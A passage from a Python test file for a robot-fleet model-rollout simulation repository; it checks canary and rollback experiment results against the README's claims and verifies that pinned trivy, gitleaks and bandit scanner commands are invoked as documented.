             "caught_in_canary": 3, "frames_by_seed": [100, 200, 300]}]
    s = m6_canary.summarize(rows)
    assert s["trials_left_out_of_the_medians"] == 1
    assert s["median_frames_in_cells_that_ever_escaped"] == 4000
    assert s["median_frames_in_cells_always_caught"] == 200
    shipped = json.loads((pathlib.Path(__file__).resolve().parent.parent
                          / "results" / "m6_canary.json").read_text())
    assert shipped["summary"]["trials_left_out_of_the_medians"] == sum(
        f is None for r in shipped["rows"] for f in r["frames_by_seed"])


def test_m1_the_poll_sweep_holds_the_model_at_the_counts_the_readme_gives_on_each_seed():
    """The README says at how many of the five poll intervals the model holds
    on the table's seed and on each of M1's two other fleet seeds, and that
    the slowest poll costs less than the model on all three. The published
    sweep is read and the other two seeds' sweeps are run here."""
    from experiments import m1_rollback
    root = pathlib.Path(__file__).resolve().parent.parent
    readme = " ".join((root / "README.md").read_text().split())
    m = re.search(r"THE LAST COLUMN IS THE MODEL, AND IT HOLDS AT (\w+) OF THESE (\w+) "
                  r"INTERVALS, on this table's one fleet seed\. On the two other fleet seeds "
                  r"this repository uses it holds at (\w+) interval and at (\w+); what holds "
                  r"on all of them is that the slowest poll costs less than the model "
                  r"predicts\.", readme)
    assert m, "README no longer states where the poll sweep holds the model on each seed"
    m1 = json.loads((root / "results" / "m1_rollback.json").read_text())
    first, *others = m1_rollback.BLANK_CELL_SEEDS
    assert m1["inputs"]["fleet_seed"] == first
    sweeps = {first: m1["poll_interval_sweep"]}
    sweeps.update({s: m1_rollback.sweep_poll_intervals(fleet_seed=s) for s in others})
    ratios = {s: [r["frames_per_robot_interval"] for r in rows] for s, rows in sweeps.items()}
    assert all(None not in v for v in ratios.values()), ratios
    held = {s: sum(x == 1.0 for x in v) for s, v in ratios.items()}
    words = dict(_NUMBER_WORDS, none=0)
    assert words[m.group(1).lower()] == held[first], (m.group(1), held)
    assert words[m.group(2).lower()] == len(ratios[first]) == len(m1_rollback.POLL_INTERVALS)
    assert sorted(words[m.group(i)] for i in (3, 4)) == sorted(held[s] for s in others), held
    assert all(rows[-1]["poll_every"] == max(m1_rollback.POLL_INTERVALS)
               and rows[-1]["frames_per_robot_interval"] < 1.0 for rows in sweeps.values()), ratios


def test_the_build_cache_is_keyed_on_the_config_and_a_part_filled_window_restarts_the_fit(
        monkeypatch):
    """build() keeps one model per (severity, config), and the monitor is
    fitted only on a run of whole-fleet windows: a part-filled window drops
    the ones collected before it."""
    import types
    trained = []
    monkeypatch.setattr(common, "_BUILT", {})
    real_train = common.model.train
    monkeypatch.setattr(common.model, "train", lambda rows, cfg: trained.append(dict(cfg))
                        or real_train(rows[:20], dict(cfg, epochs=1)))
    monkeypatch.setattr(common.model, "evaluate", lambda weights, rows: {})
    other = dict(common.CONFIG, epochs=common.CONFIG["epochs"] + 1)
    first = common.build()
    assert common.build() is first and common.build(config=other) is not first
    assert common.build(config=other) is common.build(config=dict(other))
    assert trained == [dict(common.CONFIG), other], trained
    from fleet.robot import WINDOW
    windows = [{"frames": f * WINDOW, "n": n} for n, f in enumerate((2, 1, 2, 2, 2))]
    fleet = types.SimpleNamespace(telemetry=[])
    fitted = []
    monitor = types.SimpleNamespace(fit=fitted.append)
    got = common.fit_on_full_windows(fleet, monitor, 2, 2,
                                     lambda: fleet.telemetry.append(windows[len(fleet.telemetry)]))
    assert fitted == [[windows[2], windows[3]]] and got == fitted[0], fitted


def test_m6_compares_with_no_staging_under_m1s_protocol_seed_by_seed():
    """M6's per-seed comparison with no staging is what the runs give.

    The README compares the canary of one at severity 0.10 with M1's
    no-canary cost on the same three seeds, and says on how many of them the
    canary is cheaper. Both arms are run here under the same decide step,
    and the README's count and its "On medians the row exceeds it" are rechecked.
    """
    from experiments import m1_rollback, m6_canary
    root = pathlib.Path(__file__).resolve().parent.parent
    readme = " ".join((root / "README.md").read_text().split())
    m6 = json.loads((root / "results" / "m6_canary.json").read_text())
    assert m6["inputs"]["decide_frames"] == m1_rollback.DECIDE_FRAMES
    assert m6_canary.CANARY_SEEDS == m1_rollback.BLANK_CELL_SEEDS
    canary = next(r for r in m6["rows"]
                  if r["canary_size"] == 1 and r["corrupt_fraction"] == 0.10)
    plain = [m1_rollback.run(corrupt_fraction=0.10, n_robots=16,
                             fleet_seed=s)["fleet_frames_on_bad_model"]
             for s in m1_rollback.BLANK_CELL_SEEDS]
    cheaper = sum(c < p for c, p in zip(canary["frames_by_seed"], plain))
    m = re.search(r"the canary of one is cheaper than no staging on (\w+) "
                  r"of the three seeds", readme)
    assert m, "README no longer states the per-seed comparison"
    assert _NUMBER_WORDS.get(m.group(1)) == cheaper, (
        "README says the canary of one is cheaper on %s of the three seeds; "
        "the runs give %d (canary %r, no staging %r)"
        % (m.group(1), cheaper, canary["frames_by_seed"], plain))
    row = [r for r in m6["rows"] if r["corrupt_fraction"] == 0.10]
    assert all(sorted(r["frames_by_seed"])[1] > sorted(plain)[1]
               for r in row), "the 0.10 row no longer exceeds no staging"
    m1 = json.loads((root / "results" / "m1_rollback.json").read_text())
    assert m1["inputs"]["corrupt_fraction"] == 0.40
    sixteen = next(r["fleet_frames_on_bad_model"] for r in m1["fleet_size_sweep"]
                   if r["n_robots"] == 16)
    m = re.search(r"puts sixteen robots at (\d+) frames with no canary at all AT SEVERITY "
                  r"0\.40\b.*? the no-canary cost AT 0\.10 is roughly two-thirds higher than "
                  r"(\d+), measured on the same three seeds", readme)
    assert m, "README no longer compares the 0.10 no-canary cost with sixteen robots at 0.40"
    assert int(m.group(1)) == int(m.group(2)) == sixteen, (m.groups(), sixteen)
    assert abs(sorted(plain)[1] / sixteen - 5 / 3) <= 0.1, (
        "README says roughly two-thirds higher; the runs give %r against %d" % (plain, sixteen))


def test_m6_only_the_canary_runs_the_candidate():
    """What makes a canary a canary is that the OTHER robots do not have
    it, and the registry in this repository has one pointer, so the
    separation is imposed by the target callable and by nothing else.

    A `target` that ignored the robot it was handed would still produce a
    plausible run: frames would be counted, a monitor would alert, a row would
    be written. It would just be M1 with extra steps. The state in which that
    difference has content is a fleet where some robot is NOT in the canary,
    so the test names one.
    """
    from fleet.robot import Fleet
    canary = m6._canary_ids(2)
    assert canary == {0, 1}, canary
    w, rec, _, _ = common.build()
    bad_w, bad_rec, _, _ = common.build(0.40)
    reg, _ = common.new_registry()
    reg.register(0, "v1", w, rec)
    reg.approve(0, "v1")
    reg.promote(0, "v1")
    fleet = Fleet(4, seed=900, poll_every=10)
    load = {"v1": w, "v2": bad_w}.__getitem__
    for _ in range(20):
        fleet.tick(reg, load)
    reg.register(fleet.clock, "v2", bad_w, bad_rec)
    reg.approve(fleet.clock, "v2")
    reg.promote(fleet.clock, "v2")
    # The registry now points everyone at v2 and only the target disagrees.
    # That is the state in which the parameter has content: without it every
    # robot takes the candidate and the canary is M1 with extra steps.
    staged = lambda robot, registry: ("v2" if robot.id in canary else "v1")
    for _ in range(40):
        fleet.tick(reg, load, target=staged)
    got = {r.id: r.version for r in fleet.robots}
    assert got == {0: "v2", 1: "v2", 2: "v1", 3: "v1"}, (
        "the fleet did not stage: %r. The registry's `desired` is v2, so a "
        "robot outside the canary on v2 means the target callable was not "
        "consulted and this is a full rollout wearing a canary's name" % got)


def test_m6_counts_the_whole_fleets_frames_and_not_the_canarys():
    """The cost of a bad model is what the FLEET ran, not what the watcher
    saw. Counting only the canary would make every canary look free, which is
    exactly the conclusion the experiment exists to test.

    `Fleet.tick` splits the two: `frames_by_version` accrues for every
    robot and the person counters only for `watch_ids`. This pins the split
    in the state where it has content, a fleet watching a strict subset of
    itself.
    """
    from fleet.robot import Fleet
    w, rec, _, _ = common.build()

    def drive(watch):
        fleet = Fleet(4, seed=900, poll_every=120, watch_ids=watch)
        reg, _ = common.new_registry()
        reg.register(0, "v1", w, rec)
        reg.approve(0, "v1")
        reg.promote(0, "v1")
        for _ in range(4 * 25):
            fleet.tick(reg, lambda v: w)
        return fleet.frames_on("v1"), fleet.telemetry

    whole_cost, whole_rows = drive(None)
    canary_cost, canary_rows = drive({0})
    assert whole_cost > 0 and whole_rows and canary_rows
    assert canary_cost == whole_cost, (
        "narrowing the watch changed the frame count (%d against %d), so a "
        "canary reports a cost it did not impose" % (canary_cost, whole_cost))
    # The signal must have narrowed, or the assertion above is satisfied
    # by a `watch_ids` that does nothing at all.
    assert canary_rows[-1]["frames"] < whole_rows[-1]["frames"], (
        "watch_ids did not narrow the telemetry, so this test would pass "
        "against a fleet that ignores it")


def test_m6_fits_the_fleet_monitor_before_the_canary_soak_degrades_it():
    """The full-fleet monitor is fitted BEFORE the canary soak degrades it.

    Fitting it after the soak would put a canary that had been running the
    bad model through the soak into the baseline; a baseline containing the
    regression cannot see it, and cells would come back "no alert fired" for
    a reason that has nothing to do with canaries.

    Source order is the thing being pinned, so source is what is read. The
    `fit_on_full_windows` call on `full_mon` must precede the assignment that
    narrows the fleet to the canary; if it does not, the baseline is taken
    through the canary or after it has been degraded.
    """
    # the ast, not the source text. `str.index` over the file cannot tell code
    # from a comment: moving the real fit below the soak and leaving
    # `# full_mon = RateMonitor( is fitted further down` in its place would
    # pass with the defect live in the module. A test that a COMMENT satisfies
    # is a false claim of coverage, which is worse than no test.
    tree = ast.parse(pathlib.Path(m6.__file__).read_text())
    run = next(n for n in tree.body
               if isinstance(n, ast.FunctionDef) and n.name == "run")

    def position(pred):
        """Where in run()'s own statement list the first matching one sits."""
        for i, stmt in enumerate(run.body):
            for node in ast.walk(stmt):
                if pred(node):
                    return i
        return None

    def assigns_to(node, target):
        return (isinstance(node, ast.Assign)
                and any(ast.unparse(t) == target for t in node.targets))

    def calls_named(node, name):
        return (isinstance(node, ast.Call)
                and isinstance(node.func, ast.Name) and node.func.id == name)

    fit_full = position(lambda n: calls_named(n, "fit_on_full_windows")
                        and len(n.args) > 1
                        and ast.unparse(n.args[1]) == "full_mon")
    narrow = position(lambda n: assigns_to(n, "fleet.watch_ids"))
    deploy = position(lambda n: calls_named(n, "fit_on_full_windows") is False
                      and isinstance(n, ast.Call)
                      and ast.unparse(n).startswith("reg.register(fleet.clock"))
    assert None not in (fit_full, narrow, deploy), (
        "run() no longer has the three statements this checks: "
        "fit(full_mon)=%r watch_ids=%r register=%r" % (fit_full, narrow, deploy))
    assert fit_full < narrow < deploy, (
        "the full-fleet monitor is not fitted on the healthy full fleet "
        "before the canary stage begins (full=%d narrow=%d deploy=%d)"
        % (fit_full, narrow, deploy))


@pytest.mark.parametrize("canary_size,severity,caught", [
    (8, 0.40, True), (1, 0.10, False)])
def test_m6_publishes_no_cost_for_a_fleet_that_never_finished_reverting(
        monkeypatch, canary_size, severity, caught):
    """A rollback wait that runs out before the fleet is back on v1 is an
    unmeasured trial, in both the canary branch and the full-fleet branch."""
    from experiments import m1_rollback
    assert m6.run(canary_size, severity, 900)["caught_in_canary"] is caught
    monkeypatch.setattr(m6, "MAX_FRAMES", 5)
    assert m6.run(canary_size, severity, 900) == {
        "unmeasured": m1_rollback.NO_CONVERGE, "caught_in_canary": caught}


def test_m6_counts_a_trial_whose_rollback_never_converged_as_judged(monkeypatch):
    """A canary-caught trial whose fleet never re-converged is measured and
    caught; only its cost is missing, and the summary counts it as left out."""
    from experiments import m1_rollback
    monkeypatch.setattr(m6, "run", lambda c, corrupt_fraction, fleet_seed: {
        "unmeasured": m1_rollback.NO_CONVERGE, "caught_in_canary": True})
    rows = m6.grid(sizes=(1,), severities=(0.10,), seeds=(900,))
    assert (rows[0]["measured"], rows[0]["caught_in_canary"]) == (1, 1)
    assert rows[0]["frames_by_seed"] == [None]
    assert m6.summarize(rows)["trials_left_out_of_the_medians"] == 1


def test_m6_the_grid_answers_to_the_sizes_and_seeds_it_is_handed():
    """A constant cannot follow its input, applied to the grid.

    `run_all.py --check` compares bytes, so a `grid` returning a frozen copy
    of its published rows passes forever. Hand it a shape it has never been
    published with, one size, one severity, two seeds, and a memo cannot
    answer.
    """
    calls = []

    def fake_run(c, corrupt_fraction=0.40, fleet_seed=900, **kw):
        calls.append((c, corrupt_fraction, fleet_seed))
        return {"canary_size": c, "corrupt_fraction": corrupt_fraction,
                "caught_in_canary": fleet_seed == 7,
                "fleet_frames_on_bad_model": 100 * len(calls),
                "unmeasured": None}

    real, m6.run = m6.run, fake_run
    try:
        rows = m6.grid(sizes=(3,), severities=(0.33,), seeds=(7, 8))
    finally:
        m6.run = real
    assert calls == [(3, 0.33, 7), (3, 0.33, 8)], calls
    assert len(rows) == 1, rows
    assert rows[0]["canary_size"] == 3 and rows[0]["corrupt_fraction"] == 0.33
    assert rows[0]["measured"] == 2 and rows[0]["caught_in_canary"] == 1, rows


def test_m6_an_unmeasured_trial_is_excluded_from_the_denominator():
    """A trial the monitor could never have judged is not a trial the canary
    failed. `measured` is the denominator and `trials` is the count of
    attempts, and a run that conflated them would publish a catch rate
    diluted by cells nobody looked at, a definite finding about an
    unexamined target.

    The converse. Only NO_BASELINE is that case. NO_ALERT is a soak the
    canary monitor watched for its whole length without firing, and
    excluding it would inflate the headline: a grid of silent soaks would
    report every trial caught. A silent soak is a trial the canary did not
    catch, and it belongs in the denominator.
    """
    seq = iter([
        {"unmeasured": m6.NO_BASELINE},
        {"canary_size": 1, "corrupt_fraction": 0.4, "caught_in_canary": True,
         "fleet_frames_on_bad_model": 120, "unmeasured": None}])
    real, m6.run = m6.run, lambda *a, **k: next(seq)
    try:
        rows = m6.grid(sizes=(1,), severities=(0.4,), seeds=(1, 2))
    finally:
        m6.run = real
    r = rows[0]
    assert r["trials"] == 2 and r["measured"] == 1, r
    assert r["caught_in_canary"] == 1, r
    assert r["unmeasured"] == [m6.NO_BASELINE], r

    # A silent soak is judged and counts against the
    # canary.
    seq2 = iter([
        {"unmeasured": m6.NO_ALERT},
        {"canary_size": 1, "corrupt_fraction": 0.4, "caught_in_canary": True,
         "fleet_frames_on_bad_model": 120, "unmeasured": None}])
    real2, m6.run = m6.run, lambda *a, **k: next(seq2)
    try:
        rows2 = m6.grid(sizes=(1,), severities=(0.4,), seeds=(1, 2))
    finally:
        m6.run = real2
    q = rows2[0]
    assert q["measured"] == 2, (
        "a soak the canary monitor watched to the end without firing was "
        "dropped from the denominator, which inflates the catch rate: %r" % q)
    assert q["caught_in_canary"] == 1, q


def test_m6_the_monotonic_verdict_is_computed_and_can_come_out_false():
    """`catch_rises_with_canary_size` is the question the experiment was built
    for, and the published value is `false`. A flag hard-coded either way would
    agree with the shipped file; what pins it is that both answers are
    reachable from rows.
    """
    def cell(c, caught):
        return {"canary_size": c, "corrupt_fraction": 0.4, "measured": 3,
                "caught_in_canary": caught, "frames_by_seed": [1, 2, 3]}
    rising = m6.summarize([cell(c, i) for i, c in enumerate(m6.CANARY_SIZES)])
    falling = m6.summarize([cell(c, 9 - i)
                            for i, c in enumerate(m6.CANARY_SIZES)])
    assert rising["catch_rises_with_canary_size"] is True
    assert falling["catch_rises_with_canary_size"] is False, (
        "the verdict does not follow from the rows: a strictly falling "
        "column still read as rising")


def test_m6_the_two_medians_split_on_whether_the_canary_always_caught_it():
    """The README's cost conclusion rests on these two numbers, and the only
    thing that separates them is whether the cell was caught in EVERY seed.
    A summary that pooled both into one median would still publish two
    numbers, both of them the same.
    """
    rows = [
        {"canary_size": 1, "corrupt_fraction": 0.4, "measured": 2,
         "caught_in_canary": 2, "frames_by_seed": [100, 100]},
        {"canary_size": 2, "corrupt_fraction": 0.1, "measured": 2,
         "caught_in_canary": 1, "frames_by_seed": [900, 900]}]
    s = m6.summarize(rows)
    assert s["median_frames_in_cells_always_caught"] == 100, s
    assert s["median_frames_in_cells_that_ever_escaped"] == 900, s


def test_m6_full_assembles_the_grid_and_its_summary():
    """`full()` is what `run_all.py` calls, so a wiring mistake there is
    invisible to every test above it."""
    seen = {}

    def fake_grid(*a, **k):
        seen["grid"] = True
        return [{"canary_size": 1, "corrupt_fraction": 0.4, "measured": 1,
                 "caught_in_canary": 1, "frames_by_seed": [7]}]

    real_grid, m6.grid = m6.grid, fake_grid
    try:
        out = m6.full()
    finally:
        m6.grid = real_grid
    assert seen.get("grid"), "full() did not call grid()"
    assert out["rows"][0]["frames_by_seed"] == [7], out["rows"]
    assert out["summary"]["trials_measured"] == 1, out["summary"]
    assert out["inputs"]["fleet_size"] == m6.FLEET_SIZE
    assert out["inputs"]["soak_windows"] == m6.SOAK_WINDOWS


def test_m6_is_one_of_the_files_run_all_writes():
    """The experiment exists only if the runner runs it; a module nobody
    calls publishes nothing and `run_all.py --check` would never notice it
    had gone stale."""
    from scripts import run_all
    calls = []
    real, m6.full = m6.full, lambda: calls.append("m6") or {"rows": []}
    stubs = {(m1, "full"): m1.full, (m1, "unmeasured"): m1.unmeasured,
             (m2, "run"): m2.run, (m3, "run"): m3.run,
             (m4, "run"): m4.run, (m5, "run"): m5.run,
             (m7, "full"): m7.full}
    for mod, name in stubs:
        setattr(mod, name, lambda *a, **k: {})
    m1.unmeasured = lambda out: None
    try:
        written = [n for n, _ in run_all.compute()]
    finally:
        m6.full = real
        for (mod, name), fn in stubs.items():
            setattr(mod, name, fn)
    assert "m6_canary.json" in written, (
        "run_all.compute() does not write m6_canary.json, so nothing rebuilds "
        "or checks it: %r" % (written,))
    assert calls == ["m6"], (
        "m6_canary.json was named but m6_canary.full() was never called")


def _label_gate_on_a_copy(tmp_path, monkeypatch):
    """The mutation suite with its ROOT on a copy of CLAIMS.md, README.md and
    the test files, which is all its label gate reads."""
    root = pathlib.Path(__file__).resolve().parent.parent
    suite = _load_script("mutation_suite")
    (tmp_path / "tests").mkdir()
    for path in (root / "tests").glob("test_*.py"):
        (tmp_path / "tests" / path.name).write_text(path.read_text())
    for name in ("CLAIMS.md", "README.md"):
        (tmp_path / name).write_text((root / name).read_text())
    monkeypatch.setattr(suite, "ROOT", tmp_path)
    assert suite.readme_label_problems() == []
    return suite


def test_the_label_gate_reads_claim_rows_from_claims_md_alone(tmp_path, monkeypatch):
    """A labeled row moved out of CLAIMS.md into the README is a claim the
    published count does not include, and the gate refuses it."""
    suite = _label_gate_on_a_copy(tmp_path, monkeypatch)
    name = "test_relapses_counts_the_frames_a_replica_held_the_bad_version_again"
    rows = (tmp_path / "CLAIMS.md").read_text().splitlines(keepends=True)
    row = [line for line in rows if line.startswith("|") and name in line]
    assert len(row) == 1
    (tmp_path / "CLAIMS.md").write_text("".join(l for l in rows if l != row[0]))
    (tmp_path / "README.md").write_text(
        (tmp_path / "README.md").read_text() + "\n" + row[0])
    problems = suite.readme_label_problems()
    # Not read as a row, so the entry has none; and its label is stray.
    assert any(p.startswith("no README row names the test this entry runs: " + name)
               for p in problems), problems
    assert any("outside a claim row" in p for p in problems), problems


def test_the_label_gate_tells_two_tests_of_one_name_apart(tmp_path, monkeypatch):
    """An entry pointed at a second file's test of the same name is not
    covered by the row that names the first file's."""
    suite = _label_gate_on_a_copy(tmp_path, monkeypatch)
    name = "test_relapses_counts_the_frames_a_replica_held_the_bad_version_again"
    (tmp_path / "tests" / "test_zz_probe.py").write_text(
        "def %s():\n    assert True\n" % name)
    moved = [dict(m, test="tests/test_zz_probe.py::" + name)
             if m["test"].endswith("::" + name) else m for m in suite.MUTATIONS]
    assert moved != suite.MUTATIONS
    monkeypatch.setattr(suite, "MUTATIONS", moved)
    assert suite.readme_label_problems() == [
        "README calls it mutation-checked and no entry patches for it: " + name,
        "no README row names the test this entry runs: %s in test_zz_probe.py" % name]


_TRIVY_FENCE = re.compile(r"(?ms)^([ \t]*)(`{3,}|~{3,})[^\n]*\n(.*?)^[ \t]*\2[ \t]*$")
_TRIVY_IMAGE = "aquasec/trivy@sha256:62b1e65e8869bc4b4c6aa4fa2b21595256c7c2f6018a9d9ad61caf87187c1969"
_TRIVY_RUNS = {
    ("scripts/capture_scan.py", 'docker run --rm -v "$PWD:/src:ro" -v /tmp/out:/out "$TRIVY" '
     "config /src -q --skip-check-update --format json --output /out/trivy.json"),
    ("scripts/security_scan.sh", 'docker run --rm -v "$HERE:/src:ro" "$TRIVY" config /src '
     "--quiet --skip-check-update"),
    ("scripts/security_scan.sh", 'docker run --rm -v "$HERE:/src:ro" "$TRIVY" config /src '
     "--quiet --skip-check-update --exit-code 1 --severity CRITICAL,HIGH,MEDIUM >/dev/null"),
    (".github/workflows/ci.yml", 'docker run --rm -v "$PWD:/src:ro" ' + _TRIVY_IMAGE + " config /src "
     "--quiet --skip-check-update --exit-code 1 --severity CRITICAL,HIGH,MEDIUM"),
    ("SECURITY.md", 'docker run --rm -v "$PWD:/src:ro" -v /tmp/out:/out "$TRIVY" config /src '
     "--quiet --skip-check-update --format json --output /out/trivy.json"),
}
_TRIVY_NOT_RUNS = {
    ("scripts/capture_scan.py", "Reduce a `trivy config` or `gitleaks detect` run to the reading published here."),
    ("scripts/capture_scan.py", "TRIVY=$(grep -oP '^TRIVY=\"\\K[^\"]+' scripts/security_scan.sh)"),
    ("scripts/capture_scan.py", "python3 scripts/capture_scan.py trivy /tmp/out/trivy.json"),
    ("scripts/capture_scan.py", "SECURITY.md to an artifact of a run; this does the same for trivy and"),
    ("scripts/capture_scan.py", "The one place the two tools differ, which is not papered over. Trivy"),
    ("scripts/capture_scan.py", "stamps its report with `CreatedAt`, so a trivy reading can carry a date that"),
    ("scripts/check_infra_claims.py", "A scanner reads these files and finds what a scanner knows. Trivy catches a"),
    ("scripts/security_scan.sh", "# The tree is mounted read-only. All three scanners only read: trivy walks the"),
    ("scripts/security_scan.sh", 'TRIVY="' + _TRIVY_IMAGE + '" # trivy 0.74.0'),
    ("scripts/security_scan.sh", "# Trivy exits 0 on findings unless told otherwise. The first run reports at"),
    ("scripts/security_scan.sh", 'echo "== trivy: terraform and kubernetes misconfiguration =="'),
    (".github/workflows/ci.yml", "# Trivy catches a misconfiguration. This catches a configuration that"),
    (".github/workflows/ci.yml", "# The tree is mounted read-only; trivy only reads it. It applies the"),
    (".github/workflows/ci.yml", "- name: trivy, no critical, high or medium misconfiguration"),
    ("k8s/namespace.yaml", "# read-only root filesystem; the manifests' own check and trivy hold that one."),
    ("README.md", "./scripts/security_scan.sh # trivy, gitleaks, bandit, needs Docker"),
    ("SAMPLE_RUN.md", "== trivy: terraform and kubernetes misconfiguration =="),
    ("SECURITY.md", "TRIVY=$(grep -oP '^TRIVY=\"\\K[^\"]+' scripts/security_scan.sh)"),
    ("SECURITY.md", "python3 scripts/capture_scan.py trivy /tmp/out/trivy.json"),
    ('CLAIMS.md', '| The published trivy reading is a run of the pinned image | `tests/test_experiments.py::test_the_published_trivy_reading_is_a_run_of_the_pinned_image` (mutation-checked: count passing checks as findings, accept a moving tag as a digest, or grow a finding above LOW, and the test fails) |'),
    ('CLAIMS.md', "| CI's trivy step runs the image the scanner script pins | `tests/test_experiments.py::test_ci_runs_the_trivy_image_the_scanner_script_pins` (mutation-checked: move the script's digest and the test fails) |"),
    ('CLAIMS.md', "| Each trivy run the tree publishes (the scan script's two, CI's gate, both capture recipes) applies the checks built into the pinned image, not a bundle fetched on the day | `tests/test_experiments.py::test_each_published_trivy_run_applies_the_checks_built_into_the_pinned_image` (mutation-checked) |"),
    ('README.md', '`scripts/security_scan.sh` runs trivy, gitleaks and bandit over the tree and'),
    ('README.md', 'by digest. CI runs trivy at CRITICAL, HIGH and MEDIUM, and `SECURITY.md` lists'),
    ('SECURITY.md', '`scripts/security_scan.sh` runs trivy, gitleaks and bandit against the working'),
    ('SECURITY.md', 'What the scanner covers decides what it keeps fixed. The table is trivy, at'),
    ('SECURITY.md', '| Change | Caught by trivy |'),
    ('SECURITY.md', 'asked for, and a reader without Docker cannot run it. CI runs its trivy half at CRITICAL,'),
    ('SECURITY.md', "above and suspended bucket versioning (AWS-0090, named in the trivy step's"),
    ('SECURITY.md', 'HIGH, and the ECR repository scans on push, whose absence trivy rates HIGH.'),
    ('SECURITY.md', '### Trivy and gitleaks'),
    ('SECURITY.md', 'Trivy and gitleaks have what bandit has: a captured artifact rather than'),
    ('SECURITY.md', 'prose. `scripts/capture_scan.py` writes `security/trivy_reading.json`'),
    ('SECURITY.md', 'Trivy reports 2 misconfigurations on the clean tree, both LOW, and none at'),
    ('SECURITY.md', 'READING IS FROM THE PINNED IMAGE, STAMPED 2026-11-14 BY TRIVY, copied from the'),
    ('SECURITY.md', 'THAN SMOOTHED AWAY. Trivy stamps its report, so its reading carries a date'),
    ('SECURITY.md', '`tests/test_experiments.py::test_the_published_trivy_reading_is_a_run_of_the_pinned_image`'),
    ('SECURITY.md', 'arithmetic there is tied to the code; a trivy misconfiguration is a judgment'),
    ('SECURITY.md', 'count a function of the day the scan ran rather than of the tree. Trivy also'),
    ('SECURITY.md', 'The test that holds this reads every line naming trivy in the files'),
    ('SECURITY.md', '`_trivy_texts` lists: shell scripts (.sh, .bash, .zsh, .ksh, or a "#!" first'),
    ('SECURITY.md', 'one that never names trivy, is outside it.'),
    ('SECURITY.md', 'CI RUNS THE TRIVY HALF AS A GATE. The two changes the table above shows trivy'),
    ('SECURITY.md', 'above stay accepted, so the floor sits above them. No file trivy scans tells it to skip a check:'),
    ('SECURITY.md', '`scripts/check_infra_claims.py` refuses a `trivy:ignore` or `tfsec:ignore`'),
    ('SECURITY.md', 'comment in any file of a kind trivy reads, and an ignore list or trivy config'),
    ('SECURITY.md', 'files. For a reader who runs the seven commands and not trivy, it also holds'),
    ('SECURITY.md', 'the storage controls whose absence trivy rates above LOW: the artifacts bucket blocks public access all four ways, both tables keep'),
}
#: scripts/capture_scan.py's docstring, which holds a listed run, held whole by its SHA-256.
_CAPTURE_SCAN_DOC_SHA256 = "950bb3c2680d0eccfcaaafe168c1bb1a00daeba42c7fb488200d0338d12eb0f6"
#: SECURITY.md's fenced recipe blocks, held whole.
_SECURITY_MD_RECIPES = (
    'BANDIT=$(grep -oP \'^BANDIT="\\K[^"]+\' scripts/security_scan.sh)\ndocker run --rm -v "$PWD:/src:ro" "$BANDIT" -r /src -x /src/.venv,/src/.git -f json \\\n  > /tmp/bandit.json\npython3 scripts/capture_bandit.py /tmp/bandit.json\n',
    'TRIVY=$(grep -oP \'^TRIVY="\\K[^"]+\' scripts/security_scan.sh)\ndocker run --rm -v "$PWD:/src:ro" -v /tmp/out:/out "$TRIVY" \\\n  config /src --quiet --skip-check-update --format json --output /out/trivy.json\npython3 scripts/capture_scan.py trivy /tmp/out/trivy.json\n\nGITLEAKS=$(grep -oP \'^GITLEAKS="\\K[^"]+\' scripts/security_scan.sh)\ndocker run --rm -v "$PWD:/src:ro" -v /tmp/out:/out "$GITLEAKS" \\\n  detect --source=/src --no-banner --redact --ignore-gitleaks-allow \\\n  --report-format json --report-path /out/gitleaks_history.json\nMASKS=(); for d in .venv .git terraform/.terraform; do\n  [ -d "$d" ] && MASKS+=(--tmpfs "/src/$d:ro"); done\ndocker run --rm -v "$PWD:/src:ro" "${MASKS[@]}" -v /tmp/out:/out "$GITLEAKS" \\\n  detect --no-git --source=/src --no-banner --redact --ignore-gitleaks-allow \\\n  --report-format json --report-path /out/gitleaks_tree.json\npython3 scripts/capture_scan.py gitleaks /tmp/out/gitleaks_history.json \\\n  /tmp/out/gitleaks_tree.json\n',
)


def _trivy_texts(root):
    """The text the trivy test reads, by file: each script's docstring, and
    the whole of every shell (.sh, .bash, .zsh, .ksh, or no suffix and a
    first line starting "#!"), YAML, Markdown, make, Docker, .toml, .cfg and
    .ini file outside the top-level .venv, .git, rebuild folders and
    .terraform."""
    texts = {}
    for path in _walked_python_files(root):
        if path.parent == root / "scripts":
            first = ast.parse(_capability_scan.read_as_python_does(path)).body[:1]
            texts[str(path.relative_to(root))] = "".join(
                n.value.value for n in first if isinstance(n.value, ast.Constant)
                and isinstance(n.value.value, str)) if first and hasattr(first[0], "value") else ""
    def outside(path):
        parts = path.relative_to(root).parts
        return len(parts) > 1 and (parts[0] in {".venv", ".git"} or ".terraform" in parts[:-1]
                                   or parts[0].startswith(".results_rebuild"))

    for pattern in ("*.sh", "*.bash", "*.zsh", "*.ksh", "*.yml", "*.yaml", "*.md", "Makefile*",
                    "*.mk", "Dockerfile*", "*.toml", "*.cfg", "*.ini"):
        for path in sorted(root.rglob(pattern)):
            if outside(path):
                continue
            texts[str(path.relative_to(root))] = _trivy_text_of(path.read_text(encoding="utf-8"))
    for path in sorted(root.rglob("*")):
        if path.suffix or not path.is_file() or outside(path) or str(path.relative_to(root)) in texts:
            continue
        with open(path, "rb") as fh:
            if fh.read(2) != b"#!":
                continue
        texts[str(path.relative_to(root))] = _trivy_text_of(path.read_text(encoding="utf-8"))
    return texts


def _trivy_text_of(text):
    """The part of a file the trivy test reads: all of it, so a Markdown
    file's prose and every kind of code block are read alike."""
    return text


def _names_trivy(line):
    """The line holds the word trivy, in any case, once backslashes and
    quotes are removed as the shell removes them."""
    return re.search(r"(?i)trivy", re.sub(r"[\\'\"]", "", line)) is not None


def _trivy_problems(texts, entry_names):
    """What the trivy test refuses in `texts`, or [] when it holds. Lines are
    joined where a backslash ends one, deleting the pair as the shell does,
    and split at "\n" only."""
    problems, seen = [], []
    for where, text in texts.items():
        for line in text.replace("\\\n", "").split("\n"):
            if not _names_trivy(line):
                continue
            flat = " ".join(line.split())
            if (where, flat) in _TRIVY_RUNS:
                seen.append((where, flat))
                command = next(c for c in re.split(r";|&&|\|\||\|", flat) if "trivy" in c.lower())
                if "--skip-check-update" not in command.split() or "--skip-check-update=" in flat:
                    problems.append(("a listed run without the flag in its own command", where, flat))
                continue
            result = re.fullmatch(r"(.+?) +caught", flat)
            if where == "SAMPLE_RUN.md" and result and any(
                    n.startswith(result.group(1)) for n in entry_names):
                continue
            if (where, flat) not in _TRIVY_NOT_RUNS:
                problems.append(("a line naming trivy that is not listed", where, flat))
    if sorted(seen) != sorted(_TRIVY_RUNS):
